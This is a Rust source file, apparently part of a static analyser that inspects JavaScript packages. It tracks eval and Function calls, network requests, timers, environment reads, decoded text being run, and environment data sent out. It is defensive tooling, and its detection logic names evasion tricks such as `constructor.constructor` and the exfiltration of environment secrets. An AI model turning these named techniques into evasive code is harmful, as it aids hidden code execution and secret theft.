//! Whole-file analysis. Pass 1 collects every import, declaration and alias, anywhere in the
//! file, so a name is known before its uses. Pass 2 walks calls, `new` expressions and value
//! uses: `require()` and `import()`, API calls matched against the catalog, code-loading sinks.
//! Scope questions ("is this really the imported `fs`? the global `eval`? never reassigned?")
//! are answered by Oxc's semantic analysis, never by name alone.
//!
//! Policy: nothing is dropped. A call we cannot match is an unresolved fact with a reason.

use super::{normalize_module, Binding, BindingKind, Ctx, FileImports, Require};
use super::callgraph;
use super::exports;
use super::link::LinkInfo;
use super::flow::{self, FlowHit, Site};
use super::handles::{self, Handles};
use super::summary::{self, Bound};
use forge_analysis_catalog::{Catalog, Entry, Role};
use forge_analysis_schema::{script_language, 
    Delay, Effect, FactKind, FlowSink, FunctionSummary, Lane, Quoted, RelPath, StaticFact, Timing,
    UnresolvedReason,
};
use oxc_allocator::Allocator;
use oxc_ast::ast::{
    Argument, BindingPattern, CallExpression, ComputedMemberExpression, Expression,
    IdentifierReference, ImportDeclaration, ImportExpression, NewExpression, ObjectPattern,
    PropertyKey, StaticMemberExpression, VariableDeclarator,
};
use oxc_ast_visit::{walk, Visit};
use oxc_parser::Parser;
use oxc_semantic::SemanticBuilder;
use oxc_span::{GetSpan, SourceType, Span as OxcSpan};
use std::collections::{BTreeMap, BTreeSet};

/// Objects that stand for the global scope: `globalThis.eval(x)` is `eval(x)`.
const GLOBAL_OBJECTS: [&str; 4] = ["globalThis", "window", "self", "global"];

fn key(sp: OxcSpan) -> (u32, u32) {
    (sp.start, sp.end)
}

/// The catalog entry for a global we match: code loaders (`eval`, `Function`), network
/// globals (`fetch`, `WebSocket`, `XMLHttpRequest`) and timers (`setTimeout`, ...).
pub(super) fn tracked<'c>(cat: &'c Catalog, name: &str) -> Option<&'c Entry> {
    cat.find_global(name)
        .filter(|e| matches!(e.category, Effect::CodeLoad | Effect::NetOut | Effect::Timer))
}

/// What Node does with a timer delay: anything outside 1..=2^31-1 (including NaN) becomes 1.
fn node_delay(v: f64) -> u64 {
    if (1.0..=2_147_483_647.0).contains(&v) {
        v.floor() as u64
    } else {
        1
    }
}

/// Everything the analysis of one file produces.
pub struct Analysis {
    pub file: FileImports,
    /// Places where network data may reach a code or command sink (see `flow`). Each one is
    /// also a `Flow` fact in `file.facts`.
    pub flows: Vec<FlowHit>,
    /// One per function in the file, in source order; the first is the file's top level.
    /// Empty when the file did not parse (it has one `ParseFailed` fact and nothing else).
    pub summaries: Vec<FunctionSummary>,
    /// What the project linker needs from this file: exports, the modules it loads, calls to
    /// imported names, its local call graph and the effects it performs directly.
    pub link: LinkInfo,
}

/// Returns None if the file name is not a JS/TS source type.
pub fn analyze_file(file: &RelPath, source: &str, catalog: &Catalog) -> Option<FileImports> {
    analyze_file_full(file, source, catalog).map(|a| a.file)
}

/// Like `analyze_file`, and also returns the flow hits.
pub fn analyze_file_full(file: &RelPath, source: &str, catalog: &Catalog) -> Option<Analysis> {
    let path = file.as_quoted().text();
    let source_type = SourceType::from_path(path).ok().or_else(|| {
        // A script with no extension, such as `bin/cli`, says what runs it on its first line.
        let language = script_language(path, source.as_bytes())?;
        SourceType::from_path(format!("script.{language}")).ok()
    })?;
    if max_bracket_depth(source) > MAX_BRACKET_DEPTH {
        let mut ctx = Ctx::new(file, source);
        ctx.too_deep();
        return Some(Analysis { file: ctx.finish(), flows: Vec::new(), summaries: Vec::new(), link: LinkInfo::default() });
    }
    // The parser and our walks recurse on the shape of the code. Run them on a thread with a
    // large stack so deep but allowed input has room; the depth cap above is what stops hostile
    // input. If the thread cannot be made, say so rather than fall back to a small stack.
    let outcome = std::thread::scope(|scope| {
        std::thread::Builder::new()
            .stack_size(stack_for(source.len()))
            .spawn_scoped(scope, || analyze_parsed(file, source, source_type, catalog))
            .ok()
            .map(|h| h.join())
    });
    match outcome {
        Some(Ok(a)) => Some(a),
        // A bug in the analysis is not hidden as a property of the input.
        Some(Err(panic)) => std::panic::resume_unwind(panic),
        None => {
            let mut ctx = Ctx::new(file, source);
            ctx.too_deep();
            Some(Analysis { file: ctx.finish(), flows: Vec::new(), summaries: Vec::new(), link: LinkInfo::default() })
        }
    }
}

/// Stack for the thread that parses and walks one file. Code can recurse about once per few
/// bytes (`a=>a=>a=>`, `a.b.b.b`), so the reservation grows with the file: about 4 KB per byte
/// in an unoptimised build, which is about twice what the worst chain measured needs (`a=a=a=`). Only the part
/// touched is committed. If the reservation cannot be made the file is reported, not read.
fn stack_for(source_len: usize) -> usize {
    const MIN: usize = 64 * 1024 * 1024;
    const PER_BYTE: usize = 4096;
    const MAX: usize = 8 * 1024 * 1024 * 1024;
    source_len.saturating_mul(PER_BYTE).clamp(MIN, MAX)
}

/// Deepest nesting of `(`, `[` and `{` allowed. Real code stays far below this; minified bundles
/// stay below it too. Counted on the raw text, so brackets inside strings count (a file that
/// has hundreds of unclosed ones in a string is reported, not read).
pub const MAX_BRACKET_DEPTH: usize = 200;

/// The deepest run of open `(`, `[` and `{` in `source`, counted without recursion.
pub fn max_bracket_depth(source: &str) -> usize {
    let mut depth = 0usize;
    let mut max = 0usize;
    for b in source.bytes() {
        match b {
            b'(' | b'[' | b'{' => {
                depth += 1;
                max = max.max(depth);
            }
            b')' | b']' | b'}' => depth = depth.saturating_sub(1),
            _ => {}
        }
    }
    max
}

fn analyze_parsed(file: &RelPath, source: &str, source_type: SourceType, catalog: &Catalog) -> Analysis {
    let allocator = Allocator::default();
    let ret = Parser::new(&allocator, source, source_type).parse();

    if !ret.diagnostics.is_empty() {
        let mut ctx = Ctx::new(file, source);
        ctx.parse_failed();
        return Analysis { file: ctx.finish(), flows: Vec::new(), summaries: Vec::new(), link: LinkInfo::default() };
    }

    let sem = SemanticBuilder::new().build(&ret.program);
    let ctx = Ctx::new(file, source).with_scoping(sem.semantic.scoping());

    let mut collector = Collector { ctx, catalog };
    collector.visit_program(&ret.program);
    super::reach::follow(&mut collector.ctx, catalog, &ret.program);

    let handles = handles::analyze_handles(&ret.program, sem.semantic.scoping());
    let mut matcher = Matcher { ctx: collector.ctx, catalog, sites: BTreeMap::new(), handles };
    matcher.visit_program(&ret.program);
    // Where the whole environment is read, for the check that it is not sent away.
    let mut whole_env = BTreeSet::new();
    for read in super::env::reads(&matcher.ctx, &ret.program) {
        if read.name.is_none() {
            whole_env.insert((read.source.start, read.source.end));
        }
        let detail = read.name.as_deref().map(Quoted::new);
        let mut fact = StaticFact::new(FactKind::Effect, matcher.ctx.span(read.at), detail);
        fact.effect = Some(Effect::EnvRead);
        matcher.ctx.facts.push(fact);
    }

    let flows = flow::find_flows(&ret.program, sem.semantic.scoping(), &matcher.sites);
    // False once any of the checks below gives up, so that a file is never passed over in silence.
    let mut finished = flows.finished;
    for hit in &flows.hits {
        // Located at the sink; the detail is the quoted source expression; `origin` is where
        // the data entered. An unresolved fact for the same sink (computed code) stays beside it.
        let detail = Quoted::new(matcher.ctx.text(hit.origin));
        let mut fact = StaticFact::new(FactKind::Flow, matcher.ctx.span(hit.sink), Some(detail));
        fact.origin = Some(matcher.ctx.span(hit.origin));
        fact.flow_sink = Some(match (hit.callee, hit.argument) {
            (true, _) => FlowSink::Callee,
            (false, true) => FlowSink::Argument,
            (false, false) => FlowSink::Code,
        });
        matcher.ctx.facts.push(fact);
    }

    // The same check again, with decoding calls as the sources: is stored text decoded and run?
    let decoders = super::decode::calls(&matcher.ctx, &ret.program);
    if !decoders.is_empty() {
        let mut sites: BTreeMap<(u32, u32), Site> =
            matcher.sites.iter().map(|(k, s)| (*k, Site { source: false, ..*s })).collect();
        for at in decoders {
            sites.entry(at).or_default().source = true;
        }
        // A call on a decoded value is not a hit: only what reaches a code or command argument.
        let decoded = flow::find_flows(&ret.program, sem.semantic.scoping(), &sites);
        finished &= decoded.finished;
        for hit in decoded.hits.iter().filter(|h| !h.callee) {
            let detail = Quoted::new(matcher.ctx.text(hit.origin));
            let mut fact = StaticFact::new(FactKind::Flow, matcher.ctx.span(hit.sink), Some(detail));
            fact.origin = Some(matcher.ctx.span(hit.origin));
            fact.flow_sink = Some(FlowSink::Decoded);
            matcher.ctx.facts.push(fact);
        }
    }

    let requests: BTreeSet<(u32, u32)> = matcher
        .ctx
        .facts
        .iter()
        .filter(|f| f.effect == Some(Effect::NetOut))
        .map(|f| (f.at().start_byte, f.at().end_byte))
        .collect();
    let sent = super::leak::find(&matcher.ctx, &ret.program, &whole_env, &requests);
    finished &= sent.finished;
    for leak in sent.leaks {
        let detail = Quoted::new(matcher.ctx.text(leak.origin));
        let mut fact = StaticFact::new(FactKind::Flow, matcher.ctx.span(leak.sink), Some(detail));
        fact.origin = Some(matcher.ctx.span(leak.origin));
        fact.flow_sink = Some(FlowSink::Sent);
        matcher.ctx.facts.push(fact);
    }
    if !finished {
        matcher.ctx.check_not_finished();
    }

    // Which function each fact is inside, and what each function does and reaches.
    let graph = callgraph::build(&ret.program, sem.semantic.scoping());
    let mut facts = std::mem::take(&mut matcher.ctx.facts);
    // Before anything copies a fact's ID: identical repeats get their own.
    forge_analysis_schema::number_repeats(&mut facts);
    let summaries = {
        let ctx = &matcher.ctx;
        summary::summarize(&graph, &mut facts, &|s| ctx.span(s), &|s| ctx.text(s).to_string())
    };
    let extracted = exports::extract(&ret.program, sem.semantic.scoping(), &graph, source);
    let link = {
        let ctx = &matcher.ctx;
        let bind = |decl: u32| {
            let b = ctx.table.lookup_by_decl(decl)?;
            let how = match &b.kind {
                BindingKind::Default => Bound::Default,
                BindingKind::Named { imported } => Bound::Named(imported.clone()),
                BindingKind::Namespace => Bound::Namespace,
                _ => return None,
            };
            Some((b.module.clone(), how))
        };
        summary::link_info(&graph, &facts, extracted, &bind, &|s| ctx.text(s).to_string())
    };
    matcher.ctx.facts = facts;

    let mut out = matcher.ctx.finish();
    out.facts.sort_by_key(|f| (f.at().start_byte, f.at().end_byte));
    Analysis { file: out, flows: flows.hits, summaries, link }
}

/// The identifier at the root of `a`, `a.b`, `a.b.c`. None for anything else.
fn root_ident<'x, 'a>(mut e: &'x Expression<'a>) -> Option<&'x IdentifierReference<'a>> {
    loop {
        match e {
            Expression::Identifier(id) => return Some(&**id),
            Expression::StaticMemberExpression(m) => e = &m.object,
            _ => return None,
        }
    }
}

/// Sees through `(f)` and `(0, f)`, which call `f` just the same.
pub(super) fn unwrap_callee<'x, 'a>(mut e: &'x Expression<'a>) -> &'x Expression<'a> {
    loop {
        match e {
            Expression::ParenthesizedExpression(p) => e = &p.expression,
            Expression::SequenceExpression(s) => match s.expressions.last() {
                Some(last) => e = last,
                None => return e,
            },
            _ => return e,
        }
    }
}

impl Ctx<'_> {
    /// The binding an identifier refers to, per Oxc's scope analysis.
    pub(super) fn resolve_binding(&self, id: &IdentifierReference<'_>) -> Option<Binding> {
        let scoping = self.scoping?;
        let rid = id.reference_id.get()?;
        let sym = scoping.get_reference(rid).symbol_id()?;
        let decl = scoping.symbol_span(sym).start;
        self.table.lookup_by_decl(decl).cloned().or_else(|| {
            let (kind, module) = self.reach.names.get(&decl)?.clone();
            Some(Binding { local: self.text(id.span).to_string(), module, kind, decl_start: decl })
        })
    }

    /// True if this name is not declared anywhere in the file (so it is the real global).
    /// With no scope information we cannot tell; treat it as the real thing, not hide it.
    pub(super) fn is_global_ref(&self, id: &IdentifierReference<'_>) -> bool {
        match (self.scoping, id.reference_id.get()) {
            (Some(s), Some(rid)) => s.get_reference(rid).symbol_id().is_none(),
            _ => true,
        }
    }
}

/// A module specifier that names one of the project's own files, not a package or built-in.
fn is_local_spec(spec: &str) -> bool {
    spec.starts_with("./") || spec.starts_with("../") || spec.starts_with('/') || spec == "." || spec == ".."
}

/// JavaScript's own built-in objects. A method called on one of them (`Promise.resolve()`,
/// `JSON.parse()`, `Object.keys()`) is never a Node module's method that shares its name.
/// Only trusted when the name is not bound locally.
fn is_standard_global(name: &str) -> bool {
    matches!(
        name,
        "Promise" | "Math" | "JSON" | "Object" | "Array" | "Number" | "String" | "Boolean"
            | "Symbol" | "BigInt" | "Date" | "Reflect" | "Map" | "Set" | "WeakMap" | "WeakSet"
            | "RegExp" | "Error" | "Intl" | "Atomics" | "ArrayBuffer" | "Uint8Array" | "console"
    )
}

// ---- pass 1: bindings and aliases ----

struct Collector<'s> {
    ctx: Ctx<'s>,
    catalog: &'s Catalog,
}

impl Collector<'_> {
    /// What a member of a tracked thing is, if we can say.
    fn member_of(&self, kind: &BindingKind, module: &str, name: &str) -> Option<(BindingKind, String)> {
        match kind {
            BindingKind::Namespace | BindingKind::Default => Some((
                BindingKind::Named { imported: name.to_string() },
                module.to_string(),
            )),
            BindingKind::Named { .. } | BindingKind::Opaque => {
                Some((BindingKind::Opaque, module.to_string()))
            }
            BindingKind::GlobalObject => tracked(self.catalog, name)
                .map(|_| (BindingKind::GlobalAlias { name: name.to_string() }, String::new())),
            BindingKind::GlobalAlias { .. } => None,
        }
    }

    /// What an expression stands for, if it is something we track.
    fn alias_target(&self, e: &Expression<'_>) -> Option<(BindingKind, String)> {
        match unwrap_callee(e) {
            Expression::Identifier(id) => {
                if let Some(b) = self.ctx.resolve_binding(id) {
                    return Some((b.kind, b.module));
                }
                if !self.ctx.is_global_ref(id) {
                    return None;
                }
                let name = self.ctx.text(id.span);
                if GLOBAL_OBJECTS.contains(&name) {
                    Some((BindingKind::GlobalObject, String::new()))
                } else if tracked(self.catalog, name).is_some() {
                    Some((BindingKind::GlobalAlias { name: name.to_string() }, String::new()))
                } else {
                    None
                }
            }
            Expression::StaticMemberExpression(m) => {
                let name = self.ctx.text(m.property.span);
                let (kind, module) = self.alias_target(&m.object)?;
                self.member_of(&kind, &module, name)
            }
            _ => None,
        }
    }

    /// `const [x, setX] = useState(..)` / `useReducer(..)` from React: `setX` only updates React's
    /// own state. Recognised through the import, never by the name `setX`.
    fn note_state_setter(&mut self, d: &VariableDeclarator<'_>) {
        let (BindingPattern::ArrayPattern(ap), Some(init)) = (&d.id, &d.init) else { return };
        let Expression::CallExpression(call) = unwrap_callee(init) else { return };
        let Some((BindingKind::Named { imported }, module)) = self.alias_target(&call.callee) else { return };
        if module != "react" || !(imported == "useState" || imported == "useReducer") {
            return;
        }
        if let Some(Some(BindingPattern::BindingIdentifier(id))) = ap.elements.get(1) {
            if !self.ctx.is_rewritten(id) {
                if let Some(scoping) = self.ctx.scoping {
                    self.ctx.setters.insert(scoping.symbol_span(id.symbol_id()).start);
                }
            }
        }
    }

    /// `obj[key]`: a literal key is the same as a static member; anything else is reported.
    fn computed_target(
        &mut self,
        d: &VariableDeclarator<'_>,
        m: &ComputedMemberExpression<'_>,
    ) -> Option<(BindingKind, String)> {
        let (kind, module) = self.alias_target(&m.object)?;
        let literal = match &m.expression {
            Expression::StringLiteral(l) => self.ctx.literal(l),
            _ => None,
        };
        match (&kind, literal) {
            (BindingKind::GlobalAlias { .. }, _) => None,
            (_, Some(k)) => self.member_of(&kind, &module, &k),
            (BindingKind::GlobalObject, None) => {
                let t = self.ctx.text(d.span);
                self.ctx.unresolved(d.span, UnresolvedReason::ComputedAccess, t);
                None
            }
            (_, None) => {
                let t = self.ctx.text(d.span);
                self.ctx.unresolved(d.span, UnresolvedReason::ComputedAccess, t);
                Some((BindingKind::Opaque, module))
            }
        }
    }

    fn alias_declarator(&mut self, d: &VariableDeclarator<'_>, init: &Expression<'_>) {
        let target = match unwrap_callee(init) {
            Expression::ComputedMemberExpression(m) => self.computed_target(d, m),
            other => self.alias_target(other),
        };
        let Some((kind, module)) = target else { return };
        match &d.id {
            BindingPattern::BindingIdentifier(id) => {
                let local = self.ctx.text(id.span).to_string();
                self.ctx.bind(id.span, id, local, &module, kind);
            }
            BindingPattern::ObjectPattern(p) => self.alias_pattern(p, &kind, &module),
            _ => {
                let t = self.ctx.text(d.span);
                self.ctx.unresolved(d.span, UnresolvedReason::UnsupportedSyntax, t);
            }
        }
    }

    /// `const { a, b: c } = <tracked thing>`
    fn alias_pattern(&mut self, p: &ObjectPattern<'_>, kind: &BindingKind, module: &str) {
        for prop in &p.properties {
            if prop.computed {
                let t = self.ctx.text(prop.span);
                self.ctx.unresolved(prop.span, UnresolvedReason::ComputedAccess, t);
                continue;
            }
            let key_name = match &prop.key {
                PropertyKey::StaticIdentifier(k) => Some(self.ctx.text(k.span).to_string()),
                PropertyKey::StringLiteral(l) => self.ctx.literal(l),
                _ => None,
            };
            let target = match &prop.value {
                BindingPattern::AssignmentPattern(a) => &a.left,
                other => other,
            };
            match (key_name, target) {
                (Some(name), BindingPattern::BindingIdentifier(id)) => {
                    if let Some((k, m)) = self.member_of(kind, module, &name) {
                        let local = self.ctx.text(id.span).to_string();
                        self.ctx.bind(id.span, id, local, &m, k);
                    }
                }
                _ => {
                    let t = self.ctx.text(prop.span);
                    self.ctx.unresolved(prop.span, UnresolvedReason::UnsupportedSyntax, t);
                }
            }
        }
        if p.rest.is_some() {
            let t = self.ctx.text(p.span);
            self.ctx.unresolved(p.span, UnresolvedReason::UnsupportedSyntax, t);
        }
    }
}

impl<'a> Visit<'a> for Collector<'_> {
    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        self.ctx.import_declaration(it);
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        self.ctx.declarator(it);
        self.note_state_setter(it);
        if let Some(init) = &it.init {
            // A declaration's initialiser is handled here (alias or not); it is not a stray use.
            self.ctx.consumed.insert(key(init.span()));
            self.ctx.consumed.insert(key(unwrap_callee(init).span()));
            self.alias_declarator(it, init);
        }
        walk::walk_variable_declarator(self, it);
    }
}

// ---- pass 2: calls and uses ----

struct Matcher<'s> {
    ctx: Ctx<'s>,
    catalog: &'s Catalog,
    /// Every matched call or `new`, by span: is it a network source, a code/command sink?
    sites: BTreeMap<(u32, u32), Site>,
    /// Which timer handles are cleared, thrown away, or escape.
    handles: Handles,
}

impl<'s> Matcher<'s> {
    fn import_binding(&self, id: &IdentifierReference<'_>) -> Option<Binding> {
        self.ctx.resolve_binding(id)
    }

    fn is_global(&self, id: &IdentifierReference<'_>) -> bool {
        self.ctx.is_global_ref(id)
    }

    /// None: not called `require`. Some(true): Node's global `require`.
    /// Some(false): `require` is a local name (parameter, variable, function).
    fn require_scope(&self, call: &CallExpression<'_>) -> Option<bool> {
        let Expression::Identifier(callee) = &call.callee else { return None };
        if self.ctx.text(callee.span) != "require" {
            return None;
        }
        Some(self.is_global(callee))
    }

    fn tracked_global(&self, name: &str) -> Option<&'s Entry> {
        let cat: &'s Catalog = self.catalog;
        tracked(cat, name)
    }

    fn flag_at(&mut self, sp: OxcSpan, reason: UnresolvedReason) {
        let t = self.ctx.text(sp);
        self.ctx.unresolved(sp, reason, t);
    }

    fn flag(&mut self, call: &CallExpression<'_>, reason: UnresolvedReason) {
        self.flag_at(call.span, reason);
    }

    fn flag_in(&mut self, sp: OxcSpan, reason: UnresolvedReason, module: &str) {
        let t = self.ctx.text(sp);
        self.ctx.unresolved_in(sp, reason, t, Some(module));
    }

    /// The call reaches a module we know nothing, or not enough, about.
    fn unmatched(&mut self, call: &CallExpression<'_>, module: &str) {
        let reason = if self.catalog.knows_module(module) {
            UnresolvedReason::UncatalogedMember
        } else {
            UnresolvedReason::UncoveredModule
        };
        self.flag_in(call.span, reason, module);
    }

    /// `module.name(...)` through any route: namespace, alias, or `require("m").name`.
    fn resolve(&mut self, call: &CallExpression<'_>, module: &str, name: &str) {
        let cat = self.catalog;
        if let Some(entry) = cat.find_function(module, name) {
            self.emit_effect(call, entry);
        } else if cat.find_known(module, name).is_some() {
            // Known to do nothing outside the program: a call fact, no effect, nothing unseen.
            let callee_text = self.ctx.text(call.callee.span());
            let call_fact = StaticFact::new(
                FactKind::Call,
                self.ctx.span(call.span),
                Some(Quoted::new(callee_text)),
            );
            self.ctx.facts.push(call_fact);
        } else {
            self.unmatched(call, module);
        }
    }

    /// A call fact for something the catalog knows does nothing outside the program.
    fn emit_known(&mut self, at: OxcSpan, callee: OxcSpan) {
        let callee_text = self.ctx.text(callee);
        let f = StaticFact::new(FactKind::Call, self.ctx.span(at), Some(Quoted::new(callee_text)));
        self.ctx.facts.push(f);
    }

    /// `Math.max(..)`, `JSON.parse(..)`: a member of a built-in object that is not bound
    /// anywhere in the file, and that the catalog lists as pure.
    fn known_builtin_member(&mut self, call: &CallExpression<'_>, id: &IdentifierReference<'_>, name: &str) -> bool {
        if !self.is_global(id) {
            return false;
        }
        let module = format!("global.{}", self.ctx.text(id.span));
        if self.catalog.find_known(&module, name).is_some() {
            self.emit_known(call.span, call.callee.span());
            return true;
        }
        false
    }

    /// A method call on something we cannot trace, whose name matches a catalogued API.
    fn maybe_unknown(&mut self, call: &CallExpression<'_>, name: &str) {
        if self.catalog.exports_name(name) {
            self.flag(call, UnresolvedReason::UnknownReceiver);
        }
    }

    fn emit_effect(&mut self, call: &CallExpression<'_>, entry: &Entry) {
        self.emit_parts(call.span, &call.callee, &call.arguments, entry);
    }

    /// One Call fact and one Effect fact for a matched call or `new` expression.
    fn emit_parts(
        &mut self,
        at: OxcSpan,
        callee: &Expression<'_>,
        args: &[Argument<'_>],
        entry: &Entry,
    ) {
        let callee_text = self.ctx.text(callee.span());
        let call_fact = StaticFact::new(
            FactKind::Call,
            self.ctx.span(at),
            Some(Quoted::new(callee_text)),
        );
        self.ctx.facts.push(call_fact);

        if entry.category == Effect::Timer {
            self.emit_timer(at, callee, args, entry);
            return;
        }

        let site = Site {
            source: entry.category == Effect::NetOut && entry.role == Some(Role::Source),
            sink: matches!(
                entry.category,
                Effect::CodeLoad | Effect::ProcessSpawn | Effect::DynamicLoad
            ),
            arg: None,
            handle: if entry.category == Effect::NetOut && entry.role == Some(Role::Source) {
                forge_analysis_catalog::handle_kind(&entry.id)
            } else {
                Default::default()
            },
        };
        if site.source || site.sink {
            self.sites.insert(key(at), site);
        }

        // The argument that carries the path, command, URL or code, if the catalog names one.
        let code_load = entry.category == Effect::CodeLoad;
        // `Function("a", "b", body)` compiles every argument and the body is the last one.
        let function_ctor = entry.id == "node.global.function";
        let role = entry
            .args
            .path
            .or(entry.args.command)
            .or(entry.args.url)
            .map(usize::from)
            .or(if function_ctor { args.len().checked_sub(1) } else { code_load.then_some(0) });
        let mut detail: Option<String> = None;
        let mut problem: Option<(OxcSpan, UnresolvedReason)> = None;
        if let Some(i) = role {
            match args.get(i) {
                None => {}
                Some(Argument::StringLiteral(lit)) => match self.ctx.literal(lit) {
                    Some(v) => detail = Some(v),
                    None => problem = Some((lit.span, UnresolvedReason::UnsupportedSyntax)),
                },
                Some(other) => {
                    let reason = if code_load {
                        UnresolvedReason::Eval
                    } else {
                        UnresolvedReason::ComputedAccess
                    };
                    problem = Some((other.span(), reason));
                }
            }
        }

        // A parameter name that is not written out is compiled as code too.
        if function_ctor && problem.is_none() {
            problem = args
                .iter()
                .find(|a| !matches!(a, Argument::StringLiteral(_)))
                .map(|a| (a.span(), UnresolvedReason::Eval));
        }

        let mut effect = StaticFact::new(
            FactKind::Effect,
            self.ctx.span(at),
            detail.as_deref().map(Quoted::new),
        );
        effect.effect = Some(entry.category);
        self.ctx.facts.push(effect);

        if let Some((sp, reason)) = problem {
            self.flag_at(sp, reason);
        }
    }

    /// A timer call: a Timer fact (lane, delay, cleared). A callback that is text is code
    /// being loaded, so it is also a code-load effect and a flow sink.
    fn emit_timer(
        &mut self,
        at: OxcSpan,
        callee: &Expression<'_>,
        args: &[Argument<'_>],
        entry: &Entry,
    ) {
        let mut problems: Vec<(OxcSpan, UnresolvedReason)> = Vec::new();

        let lane = if entry.repeats {
            Lane::Recurring
        } else if entry.args.delay.is_none() {
            Lane::Immediate
        } else {
            Lane::Deferred
        };
        let delay_ms = match entry.args.delay {
            None => Delay::Known(0),
            Some(i) => match args.get(usize::from(i)) {
                None => Delay::Known(1),
                Some(Argument::NumericLiteral(n)) => Delay::Known(node_delay(n.value)),
                Some(other) => {
                    problems.push((other.span(), UnresolvedReason::RuntimeDelay));
                    Delay::Unresolved
                }
            },
        };

        // `Some(detail)`: the callback is text that will be run as code.
        let mut code: Option<Option<String>> = None;
        let mut sink = false;
        let callback = entry.args.callback;
        if let Some(arg) = callback.and_then(|i| args.get(usize::from(i))) {
            match arg {
                Argument::ArrowFunctionExpression(_) | Argument::FunctionExpression(_) => {}
                // a function we can name, or a value we cannot tell apart from one; if it is
                // network data the flow check reports it
                Argument::Identifier(_) => sink = true,
                Argument::StringLiteral(lit) => {
                    sink = true;
                    match self.ctx.literal(lit) {
                        Some(v) => code = Some(Some(v)),
                        None => {
                            code = Some(None);
                            problems.push((lit.span, UnresolvedReason::UnsupportedSyntax));
                        }
                    }
                }
                Argument::TemplateLiteral(_) | Argument::BinaryExpression(_) => {
                    sink = true;
                    code = Some(None);
                    problems.push((arg.span(), UnresolvedReason::Eval));
                }
                other => {
                    sink = true;
                    problems.push((other.span(), UnresolvedReason::EventHandler));
                }
            }
        }
        self.sites.insert(key(at), Site { source: false, sink, arg: callback, ..Site::default() });

        let callee_text = self.ctx.text(callee.span());
        let mut timer = StaticFact::new(
            FactKind::Timer,
            self.ctx.span(at),
            Some(Quoted::new(callee_text)),
        );
        timer.timing = Some(Timing { lane, delay_ms, cleared: self.handles.cleared(at) });
        self.ctx.facts.push(timer);

        if let Some(detail) = code {
            let mut effect = StaticFact::new(
                FactKind::Effect,
                self.ctx.span(at),
                detail.as_deref().map(Quoted::new),
            );
            effect.effect = Some(Effect::CodeLoad);
            self.ctx.facts.push(effect);
        }

        for (sp, reason) in problems {
            self.flag_at(sp, reason);
        }
    }

    /// `eval(...)`, `Function(...)`: the unshadowed global, or a local we cannot trust.
    fn global_call(&mut self, call: &CallExpression<'_>, id: &IdentifierReference<'_>) {
        let name = self.ctx.text(id.span);
        if self.tracked_global(name).is_none() && self.is_global(id) && self.catalog.find_known("global", name).is_some() {
            self.emit_known(call.span, call.callee.span());
            return;
        }
        let Some(entry) = self.tracked_global(name) else { return };
        if self.is_global(id) {
            self.emit_effect(call, entry);
        } else {
            self.flag(call, UnresolvedReason::AmbiguousBinding);
        }
    }

    /// `globalThis.eval(...)`. Returns true if it was one.
    fn global_object_call(
        &mut self,
        call: &CallExpression<'_>,
        id: &IdentifierReference<'_>,
        name: &str,
    ) -> bool {
        if !GLOBAL_OBJECTS.contains(&self.ctx.text(id.span)) || !self.is_global(id) {
            return false;
        }
        match self.tracked_global(name) {
            Some(entry) => {
                self.emit_effect(call, entry);
                true
            }
            None => false,
        }
    }

    /// `<global object>["eval"](...)` or `<global object>[name](...)`.
    fn computed_on_global(&mut self, call: &CallExpression<'_>, key_expr: &Expression<'_>) {
        let literal = match key_expr {
            Expression::StringLiteral(l) => self.ctx.literal(l),
            _ => None,
        };
        match literal {
            Some(k) => {
                if let Some(entry) = self.tracked_global(&k) {
                    self.emit_effect(call, entry);
                }
            }
            None => self.flag(call, UnresolvedReason::ComputedAccess),
        }
    }

    fn member_call(&mut self, call: &CallExpression<'_>, m: &StaticMemberExpression<'_>) {
        let name = self.ctx.text(m.property.span);

        // x.constructor.constructor("code"): the classic way to reach Function without naming it.
        if name == "constructor" {
            if let Expression::StaticMemberExpression(inner) = &m.object {
                if self.ctx.text(inner.property.span) == "constructor" {
                    self.flag(call, UnresolvedReason::Reflection);
                    return;
                }
            }
        }

        // require("m").name(...)
        if let Expression::CallExpression(inner) = &m.object {
            if let Some((outcome, _)) = self.ctx.classify_call(inner) {
                // A dynamic require was already reported when the inner call was visited.
                if let Require::Literal(lit) = outcome {
                    let module = normalize_module(&lit);
                    self.resolve(call, &module, name);
                }
                return;
            }
        }

        match &m.object {
            Expression::Identifier(id) => match self.import_binding(id) {
                Some(b) => match &b.kind {
                    BindingKind::Namespace | BindingKind::Default => {
                        self.resolve(call, &b.module, name)
                    }
                    // `api.run()` where `api` is a name imported from one of our own files:
                    // the linker cannot follow a method of an imported value, but it is not
                    // a module the catalog fails to cover either. The call stays in the list
                    // of calls we could not trace, named, and the file's functions that are
                    // stored in objects may run from its top level.
                    BindingKind::Named { .. } if is_local_spec(&b.module) => {}
                    BindingKind::Named { .. } | BindingKind::Opaque => {
                        self.unmatched(call, &b.module)
                    }
                    BindingKind::GlobalObject => {
                        if let Some(entry) = self.tracked_global(name) {
                            self.emit_effect(call, entry);
                        }
                    }
                    BindingKind::GlobalAlias { .. } => {}
                },
                None => {
                    if self.known_builtin_member(call, id, name) {
                        return;
                    }
                    if !self.global_object_call(call, id, name)
                        && !(self.is_global(id) && is_standard_global(self.ctx.text(id.span)))
                    {
                        self.maybe_unknown(call, name);
                    }
                }
            },
            other => match root_ident(other).and_then(|id| self.import_binding(id)) {
                Some(b) => match &b.kind {
                    BindingKind::GlobalObject | BindingKind::GlobalAlias { .. } => {}
                    _ => self.unmatched(call, &b.module),
                },
                None => self.maybe_unknown(call, name),
            },
        }
    }

    /// True for a name declared as the setter of `useState` / `useReducer`.
    fn is_state_setter(&self, id: &IdentifierReference<'_>) -> bool {
        let Some(scoping) = self.ctx.scoping else { return false };
        let Some(rid) = id.reference_id.get() else { return false };
        let Some(sym) = scoping.get_reference(rid).symbol_id() else { return false };
        self.ctx.setters.contains(&scoping.symbol_span(sym).start)
    }

    /// A call whose target is a module or a member of one only by way of where it travelled:
    /// `o.run()`, `get().exec()`, `list[0]()`. Returns true if it was dealt with.
    fn travelled_call(&mut self, call: &CallExpression<'_>) -> bool {
        let callee = unwrap_callee(&call.callee);
        match callee {
            // A plain name, or a member of a name that is bound, is matched the ordinary way.
            Expression::Identifier(_) => return false,
            Expression::StaticMemberExpression(m) => {
                if root_ident(&m.object).is_some_and(|id| self.import_binding(id).is_some())
                    && !matches!(m.object, Expression::StaticMemberExpression(_))
                {
                    return false;
                }
